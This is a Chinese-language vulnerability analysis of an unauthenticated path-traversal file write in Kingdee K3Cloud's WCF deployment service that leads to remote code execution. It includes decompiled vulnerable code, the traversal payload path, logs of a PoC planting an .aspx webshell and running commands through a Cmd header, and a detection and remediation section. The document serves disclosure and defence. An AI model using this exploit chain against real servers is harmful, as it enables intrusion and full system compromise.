# 金蝶云星空 K3Cloud K3CloudManager WCF 部署服务 未认证任意文件写 → RCE 原理分析

> 分析环境：K3Cloud 9.0.553.10 ｜ `Kingdee.BOS.Management.ManagementService.Core.dll`（FileVersion 9.0.553.10）｜ Windows Server / IIS 10 / .NET Framework 4.8
> 反编译工具：ilspycmd
> 结论：**未认证、SYSTEM 权限任意文件写 → 代码执行**；默认安装即存在利用面，**8098 入站放行即为远程未认证 RCE**，防火墙未放行时为本机回环 RCE 原语

---

## 0. 全链鸟瞰

```
攻击者 ──SOAP──▶ http://<host>:8098/App/mservice   (K3CloudManager 服务托管的 WCF 端点, 无认证; 需 8098 入站放行)
                     │
                     ├─ ① BeginPostStream(stream)          任意字节 → Temp\ManagementService\PostStream\{GUID}
                     │
                     └─ ② EndPostStream(GUID, newName)     Path.Combine(KDExtPkg, newName) 无校验
                                                              newName = ..\..\..\WebSite\RptTimingFilePath\x.aspx
                                                              File.Move → ★ 穿越写入 (LocalSystem 身份)
攻击者 ──GET───▶ http://<host>/k3cloud/RptTimingFilePath/x.aspx
                     │
                     └─ ③ IIS 编译执行 .aspx  →  Process.Start(cmd)  ← RCE (IIS 应用池身份)
```

---

## 1.攻击面：一个不该对外的 WCF 端点

**位置**：`Kingdee.BOS.Management.ManagementService.exe` / `WCFHost`（服务 `K3CloudManager`，`ServiceAccount.LocalSystem`）

### 服务安装（服务以 SYSTEM 运行）

```csharp
public MServiceInstaller()
{
    processInstaller = new ServiceProcessInstaller();
    serviceInstaller.StartType = ServiceStartMode.Automatic;
    serviceInstaller.ServiceName = "K3CloudManager";
    processInstaller.Account = ServiceAccount.LocalSystem;     // ★ SYSTEM
    ...
}
```

### 端点地址（`Kingdee.BOS.Management.ManagementService.exe.Config`，出厂默认）

```xml
<add key="HostProxy"           value="net.tcp://localhost:8087/App/hostproxy" />
<add key="DeployerService"     value="net.tcp://localhost:8088/App/mservice" />
<add key="HostProxy_Http"      value="http://localhost:8097/App/hostproxy" />
<add key="DeployerService_Http" value="http://localhost:8098/App/mservice" />
```

配置写的是 `localhost`，但服务**实际监听在对外网卡接口上**：防火墙放行 8098 前从第二台主机连接超时，仅放行该端口后立即可达——拦截发生在 Windows 防火墙而非绑定，监听不限于回环。`netstat` Local Address 当时未留档，是否为 `0.0.0.0` 全网卡未确认。详见下节「网络可达性前置条件」。

### 绑定（`WCFHostFactory`，无任何安全设置）

```csharp
private static ServiceHost CreateBasicHttpBindingHost<Ti, Tc>(Uri url, List<string> addresses) where Tc : Ti
{
    ServiceHost serviceHost = new ServiceHost(typeof(Tc), url);
    BasicHttpBinding basicHttpBinding = new BasicHttpBinding();
    basicHttpBinding.Security.Mode = BasicHttpSecurityMode.None;          // ★ 无传输安全、无消息安全、无认证
    basicHttpBinding.MaxReceivedMessageSize = 2147483647L;                // 2GB
    basicHttpBinding.ReceiveTimeout = TimeSpan.MaxValue;
    basicHttpBinding.ReaderQuotas = XmlDictionaryReaderQuotas.Max;
    basicHttpBinding.MessageEncoding = WSMessageEncoding.Mtom;
    ...
    serviceHost.AddServiceEndpoint(typeof(Ti), basicHttpBinding, address);   // ★ 地址由配置决定, 跨主机实测监听在对外接口
}
```

### 托管的契约

```csharp
private static ServiceHost CreateDeployerHost(string url, List<string> addresses)
{
    return WCFHostFactory.CreateHost<IWebServerDeployer, WebServerDeployer>(url, addresses);
}
```

`IWebServerDeployer`（`Kingdee.BOS.DeployService.Contract.dll`）共 **134 个 [OperationContract]**，全部通过这一端点暴露。`?wsdl` 未认证可取：

```
GET http://<host>:8098/App/mservice?wsdl   → 200, 64380 bytes, 134 operations
SOAPAction: http://tempuri.org/IWebServerDeployer/<Method>
```

实测无凭据直接调用：

```
GetAPIVersion() → 6
GetMCUrl()      → http://localhost:8000/
```

### 1.1网络可达性前置条件

测试拓扑：攻击机 `172.20.10.2`（macOS）→ 目标 `172.20.10.6`（Windows Server / IIS 10，K3Cloud 9.0.553.10，主机名 `bangwan`），同网段二层可达。

**放行前（Windows 防火墙默认状态）**：

| 端口                        | 结果                                       |
| ------------------------- | ---------------------------------------- |
| 80 / 443 / 3389           | open（IIS、RDP 正常响应，主机在线）                  |
| 8098 / 8097 / 8087 / 8088 | **connect 超时（filtered，无 SYN-ACK/无 RST）** |

**放行后（仅在目标机 Windows 防火墙放行 8098 入站，其余三端口未放行）**：

```
GET http://172.20.10.6:8098/App/mservice?wsdl
  → HTTP 200, 64380 bytes, 134 个操作
    （请求 Host 头为 172.20.10.6:8098，非 localhost——http.sys 按端口路由，无需 Host 头绕过）

匿名 SOAP GetAPIVersion()
  → <GetAPIVersionResult>6</GetAPIVersionResult>

8097 / 8087 / 8088（未放行）→ 仍然超时
```

**判定**：

1. 服务监听**不限于回环**：同一 TCP 目标、唯一变量是防火墙规则，连接由超时变为 200——拦截发生在防火墙，而非绑定到 127.0.0.1。
2. **默认安装（防火墙未放行）时外部主机不可达**：漏洞此时表现为"本机未认证 RCE 原语"（回环流量不过防火墙，本机利用不受影响）。
3. **8098 入站放行即为远程未认证 RCE**。典型必然放行场景：分布式部署（管理中心与业务服务器分离时，这些端口必须对管理网开放）；或管理员为部署/运维放行过端口。
4. 一个 HTTP 绑定（8098）即可完成全链利用，不依赖 8088/8097/8087。

---

## 2.根因：`EndPostStream` 的路径穿越

**位置**：`Kingdee.BOS.Management.ManagementService.Core.WebServerDeployer`

### 上传：内容完全受控

```csharp
public string BeginPostStream(Stream stream)
{
    try
    {
        string text = Path.Combine(PostStreamPath, Guid.NewGuid().ToString());   // PostStreamPath = Temp\ManagementService\PostStream
        using (FileStream fileStream = new FileStream(text, FileMode.OpenOrCreate, FileAccess.Write))
        {
            byte[] array = new byte[1048576];
            for (int num = stream.Read(array, 0, array.Length); num > 0; num = stream.Read(array, 0, array.Length))
            {
                fileStream.Write(array, 0, num);          // ★ 任意字节原样落盘
            }
        }
        return Path.GetFileName(text);                     // 返回 GUID
    }
    ...
}
```

无类型校验、无扩展名校验、无内容校验。调用者拿到 GUID 作为后续句柄。

### 落盘：目标路径完全受控

```csharp
public string EndPostStream(string orgFileName, string newName)
{
    try
    {
        string sourceFileName = Path.Combine(PostStreamPath, orgFileName.ToString());
        string path = Path.Combine(K3CloudTempDirectory.GetInstallLogPath(), "ManagementService");
        string text = Path.Combine(path, "KDExtPkg");
        if (!Directory.Exists(text))
        {
            Directory.CreateDirectory(text);
        }
        text = Path.Combine(text, newName);                // ★★★ newName 直接拼接, 无任何路径校验
        if (File.Exists(text))
        {
            File.Delete(text);                             // ★ 覆盖已存在文件
        }
        File.Move(sourceFileName, text);                   // ★ 任意位置写入任意内容
        return Path.Combine(text);
    }
    ...
}
```

**分析**：
- `newName` 来自 SOAP 请求体，直接 `Path.Combine`，**没有 `..` 检查、没有 `GetFullPath` 规范化、没有白名单根目录约束**
- 本机实测：`Path.Combine(K3CloudInstallPath\Temp\ManagementService\KDExtPkg, "..\..\k3wcf_probe.txt")` 原样返回未规范化路径，`File.Move` 成功执行，探针落盘 `K3Cloud\Temp\k3wcf_probe.txt`，**文件属主 `BUILTIN\Administrators`**（SYSTEM 写入）
- `File.Exists → File.Delete` 逻辑意味着**可覆盖服务器上任意已存在文件**（含 Bin 下的 DLL、web.config、系统文件）
- 设计意图：`KDExtPkg` 目录用于存放上传的扩展包（`ApplyExtPackage` 的输入），`newName` 本应是包文件名——开发者默认它来自可信的管理中心前端

---

## 3.从任意写到 RCE

### 落点选择

穿越写入的目标目录需要满足：在 IIS 站点物理路径内 + 未被 `accessPolicy` 限制为 Read + 未被专用 handler 接管。金蝶 `Web.config` 的加固只覆盖了三个目录：

```xml
<location path="TempfilePath">              <system.webServer><handlers accessPolicy="Read" /></system.webServer></location>
<location path="TemplateFiles">             <system.webServer><handlers accessPolicy="Read" /></system.webServer></location>
<location path="FileUpLoadServices/FileUpLoadsTempfilePath"> <handlers accessPolicy="None" /></location>
```

站点根下另有 ~40 个子目录无任何限制。实测 `RptTimingFilePath`（第一个候选）写入的 `.aspx` 即被 IIS 编译执行。

（`UploadFiles` 目录被 `<add name="UploadFiles" path="FileUpLoadServices/UploadFiles/*.*" ...>` handler 接管，写入成功但 `.aspx` 不执行，返回 404.0。）

### 相对路径计算

```
写入基准:  {InstallRoot}\K3Cloud\Temp\ManagementService\KDExtPkg\
目标:      {InstallRoot}\K3Cloud\WebSite\<dir>\x.aspx
相对:      ..\..\..\WebSite\<dir>\x.aspx        (KDExtPkg → ManagementService → Temp → K3Cloud)
```

绝对路径同样可行：`Path.Combine(base, "C:\\...\\x.aspx")` 当第二参数为 rooted path 时**丢弃 base 直接返回**。

### 执行

IIS 对 `.aspx` 即时编译 → 页面代码以应用池身份运行 → `Process.Start`。

---

## 4.实测记录

```
[1] BeginPostStream (base64 in envelope)
    HTTP 200 → orgFileName = 6996a572-53ec-4189-bbd1-8dd9e68a578b

[2] EndPostStream  newName=..\..\..\WebSite\RptTimingFilePath\k32b1d6079.aspx
    HTTP 200 → C:\Program Files (x86)\Kingdee\K3Cloud\Temp\ManagementService\KDExtPkg\..\..\..\WebSite\RptTimingFilePath\k32b1d6079.aspx
    磁盘: 591B, 属主 BUILTIN\Administrators

[3] GET /k3cloud/RptTimingFilePath/k32b1d6079.aspx   (Cmd: whoami & hostname & ipconfig | findstr IPv4)
    HTTP 200 → KD_WCF_RCE[nt authority\network service / <hostname> / <内网IP列表>]
```

服务端日志（`Services\ManagementService\Log\<date>\Cloud.log`）完整记录了三步，无任何异常：

```
INFO - Begin Upload file:...\PostStream\6996a572-...
INFO - Finish post file:...\PostStream\6996a572-...
INFO - End upload file 6996a572-...=>..\..\..\WebSite\RptTimingFilePath\k32b1d6079.aspx
```

### 跨主机复现（2026-12-17，172.20.10.2 → 172.20.10.6:8098，防火墙放行 8098 后）

```
$ python3 poc_k3cloud_wcf_rce.py -u http://172.20.10.6:8098/App/mservice -c "whoami & hostname"
[*] 目标: WCF=http://172.20.10.6:8098/App/mservice  WEB=http://172.20.10.6/k3cloud/  命令='whoami & hostname'
[*] WCF 端点未认证可达 (GetAPIVersion=6)
[*] 穿越写入成功: C:\Program Files (x86)\Kingdee\K3Cloud\Temp\ManagementService\KDExtPkg\..\..\..\WebSite\RptTimingFilePath\k3be8904d1.aspx
[+] RCE 成功 | webshell: http://172.20.10.6/k3cloud/RptTimingFilePath/k3be8904d1.aspx
[+] 命令输出:
nt authority\network service
bangwan
```

不经 PoC、直接 GET + `Cmd` 头的独立复核：

```
GET /k3cloud/RptTimingFilePath/k3be8904d1.aspx
Cmd: echo K3WCF_CONFIRMED & whoami
→ HTTP 200  KD_WCF_RCE[K3WCF_CONFIRMED \n nt authority\network service ]
```

---

##  检测与修复

**检测指纹**：
- 到 `:8098/App/mservice` / `:8097/App/hostproxy` 的任何**非管理中心来源**请求（这两个端口正常只应被本机 ManageSite 访问）
- SOAPAction 含 `IWebServerDeployer/BeginPostStream` 或 `/EndPostStream`
- `EndPostStream` 的 `<newName>` 含 `..` 或 `:\`
- `Services\ManagementService\Log\*\Cloud.log` 中出现 `End upload file ...=>..\..\` 
- `WebSite\` 下非预期出现属主为 `Administrators`/`SYSTEM` 的 `.aspx`

**修复方向**：
1. WCF 绑定加认证（`Security.Mode` 改为 `TransportWithMessageCredential` 或自定义 `UserNamePasswordValidator`）——`ClientIdentity` 配置项已存在，应在消息层强制校验
2. 端点绑定收敛到 `127.0.0.1`（配置虽写 `localhost`，实测监听在对外接口），并保持 Windows 防火墙默认拒绝 8097/8098/8087/8088 入站；分布式部署必须开放时，仅对管理网段放行并落实第 1 条的认证
3. `EndPostStream` 对 `newName` 做 `Path.GetFileName()` 白名单化（丢弃任何目录部分），或 `Path.GetFullPath` 后校验落在 `KDExtPkg` 根内
4. `BeginPostStream` 校验扩展名/内容类型
5. 网络层：`IWebServerDeployer` 是**部署期**操作，运行期生产环境不应对外可达

---

## 5. 复现材料

| 文件 | 说明 |
|---|---|
| `poc/poc_k3cloud_wcf_rce.py` | 完整利用链（上传 → 穿越写 → 执行 → 回显），参数化命令 |
| `packets/wcf_1_beginpoststream.txt` | Step 1 原始 SOAP 请求 |
| `packets/wcf_2_endpoststream.txt` | Step 2 原始 SOAP 请求（含穿越 payload） |
| `packets/wcf_3_trigger.txt` | Step 3 原始 GET（含 Cmd 头） |

关键反编译位置索引：
- `WCFHostFactory.CreateBasicHttpBindingHost`（Security.Mode=None）：`Kingdee.BOS.Management.ManagementService.exe`
- `WebServerDeployer.BeginPostStream` / `EndPostStream`：`ManagementService.Core.dll`
- `IWebServerDeployer` 契约（134 操作）：`Kingdee.BOS.DeployService.Contract.dll`
- 端点配置：`Services\ManagementService\Kingdee.BOS.Management.ManagementService.exe.Config`
